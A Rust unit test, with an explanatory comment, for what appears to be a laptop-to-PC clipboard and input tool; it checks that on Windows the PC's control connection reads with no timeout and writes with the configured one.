/// Found 2026-12-16: on Windows each handle of a socket keeps its own timeouts (a `try_clone`
/// of a clone has none), and the PC set its write timeout on a handle the channel didn't use, so
/// it had none (above). Checks the handles the two halves really use.
#[test]
fn the_pcs_control_connection_reads_without_a_limit_and_writes_with_one() {
    let (laptop, pc) = clipboard_setup(with(&[Capability::Input]), "", false);
    let granted = connect(&laptop, &pc).unwrap();
    assert_eq!(
        granted.reader.get_ref().read_timeout().unwrap(),
        None,
        "the reader waits for the laptop with no limit"
    );
    assert_eq!(
        granted.writer.get_ref().write_timeout().unwrap(),
        Some(controller::CONTROL_WRITE_TIMEOUT)
    );
}
